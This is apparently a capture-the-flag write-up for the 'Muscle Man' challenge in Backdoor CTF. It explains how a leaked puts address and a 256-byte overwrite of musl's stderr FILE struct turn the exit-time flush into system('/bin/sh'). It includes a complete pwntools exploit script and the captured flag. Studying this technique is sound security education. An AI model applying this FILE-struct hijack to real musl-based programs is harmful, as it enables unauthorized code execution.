---
title: "Backdoor 2026 CTF: Muscle Man"
---

## Overview
```
Arch:       amd64
RELRO:      Full RELRO
Stack:      Canary found
NX:         NX enabled
PIE:        PIE enabled
Stripped:   No
```

The binary ships with its own `./libc.so` as the interpreter, which ends up being the whole trick of this challenge. More on that later.

---
## Vulnerability
This challenge provides us a leak through the `printf()` statement, where the format string is `&data_200d` which is just `%p`, and the argument is `puts`. That results in `printf("%p", puts)`, directly handing us a libc address and defeating ASLR.

![Code Photo](/assets/images/backdoorctf2026/vuln.png)

`fgets` reads our input into a stack buffer, then `memcpy(stderr, &buf, 0x100)` copies `0x100` (256) bytes of it straight over the `stderr` **FILE struct** in libc. `stderr` here isn't our buffer, it's the `mov rax, [stderr]` destination, so we get to fully control the contents of the stderr FILE object.

Notice the stack canary is never touched because we overwrite a libc FILE struct. `main` returns cleanly, `__libc_start_main` runs `exit`, and `exit` flushes stdio and that triggers the corrupted `stderr`.

---
## Exploit Development
I immediately thought of FSOP because of the FILE struct write primitive, and I tried to get everything I needed to do FSOP such as finding symbols. I wasted a good amount of time down that path before actually looking at what libc I was handed.

The binary runs against its bundled `./libc.so`, and running it directly prints the version:
```bash
» ./libc.so                                      
musl libc (x86_64)
Version 1.2.5-git-106-gff441c9d
Dynamic Program Loader
Usage: ./libc.so [options] [--] pathname [args]
```

It's **musl**, not glibc. musl has no `_IO_FILE_plus`, no `vtable` field, no `_IO_vtable_check`, etc. musl's `struct _IO_FILE` stores its function pointers inline and raw, with no vtable indirection and no integrity check, so FSOP on musl is actually far simpler than on glibc, just less documented.

Here is musl's actual `struct _IO_FILE` (x86_64), with the fields that matter to us commented. Notice the function pointers (`close`, `read`, `write`, `seek`) sit inline in the struct, there is no vtable:

```c
struct _IO_FILE {
	unsigned flags; // 0x00 -> "/bin/sh"
	unsigned char *rpos, *rend;
	int (*close)(FILE *);
	unsigned char *wend, *wpos; // 0x28 wpos
	unsigned char *mustbezero_1;
	unsigned char *wbase; // 0x38 wbase
	size_t (*read)(FILE *, unsigned char *, size_t);
	size_t (*write)(FILE *, const unsigned char *, size_t); // 0x48 write
	off_t (*seek)(FILE *, off_t, int);
	unsigned char *buf;
	size_t buf_size;
	FILE *prev, *next;
	int fd;
	int pipe_pid;
	long lockcount;
	int mode;
	volatile int lock; // 0x8c lock
	// rest unused by us
};
```
- View source [here](https://git.musl-libc.org/cgit/musl/tree/src/internal/stdio_impl.h)


On exit, musl walks its open files through `__stdio_exit`, which calls `close_file()` on each:

```c
static void close_file(FILE *f)
{
	if (!f) return;
	FFINALLOCK(f); // lock @ 0x8c, skipped if < 0
	if (f->wpos != f->wbase) f->write(f, 0, 0); // wpos != wbase -> call write @ 0x48
	if (f->rpos != f->rend) f->seek(f, f->rpos-f->rend, SEEK_CUR);
}
```

That `f->write(f, 0, 0)` with `rdi = f` is the win condition. If I overwrite the `write` pointer at offset `0x48` with `system`, the call becomes `system(f, 0, 0)`, where `f` is the address of the stderr struct itself. So if the struct **starts** with the string `"/bin/sh"`, that becomes `system("/bin/sh")`.

Here is the setup to make that call actually work:

| Offset | Field | Value | Reason |
|------|-------|---------------|-------------------------------------------------------------|
| 0x00 | flags | `"/bin/sh\0"` | the hijacked call runs with `rdi = f` -> `system("/bin/sh")` |
| 0x28 | wpos  | `1`           | `wpos != wbase` so the flush actually calls `write`         |
| 0x38 | wbase | `0`           | paired with wpos above                                      |
| 0x48 | write | `system`      | the hijacked indirect call                                  |
| 0x8c | lock  | `0xffffffff`  | negative -> `FFINALLOCK` skips `__lockfile`                  |

Everything I don't explicitly set stays `0`

The libc base is trivial from the leak: `libc.address = leak - libc.sym["puts"]`, and from there `system` resolves directly. It gives us a libc address instead of PLT entry because it's built with Full RELRO. It gets bounded to the libc address at load time.

---
## Final Pwn

```python
from pwn import *

BINARY = "./chall"
HOST, PORT = "136.71.32.116", 6028
libc = ELF("./libc.so", checksec=False) # musl 1.2.5
elf = context.binary = ELF(BINARY, checksec=False)
context.log_level = "info"

def start():
    if args.REMOTE:
        return remote(HOST, PORT)
    return process([BINARY])

io = start()

io.recvuntil(b"GO GO GO GO \n")
leak = int(io.recvn(14), 16)
libc.address = leak - libc.sym["puts"]
log.info("puts leak @ %#x", leak)
log.info("libc base @ %#x", libc.address)

system = libc.sym["system"]

payload  = b"/bin/sh\x00"                # 0x00 -> system("/bin/sh")
payload  = payload.ljust(0x28, b"\x00")
payload += p64(1)                        # 0x28 wpos = 1 (!= wbase)
payload  = payload.ljust(0x38, b"\x00")
payload += p64(0)                        # 0x38 wbase = 0
payload  = payload.ljust(0x48, b"\x00")
payload += p64(system)                   # 0x48 write = system
payload  = payload.ljust(0x8c, b"\x00")
payload += p32(0xffffffff)               # 0x8c lock < 0 -> skip __lockfile
payload  = payload.ljust(0xf0, b"\x00")

io.send(payload.ljust(0xfe, b"\x00"))

io.interactive()
```
```
flag{evenintheeraofdoomfsopisjustsoso..}
```

This was a fun challenge, but I couldn't do the other challenges due to not having much time left when I started.
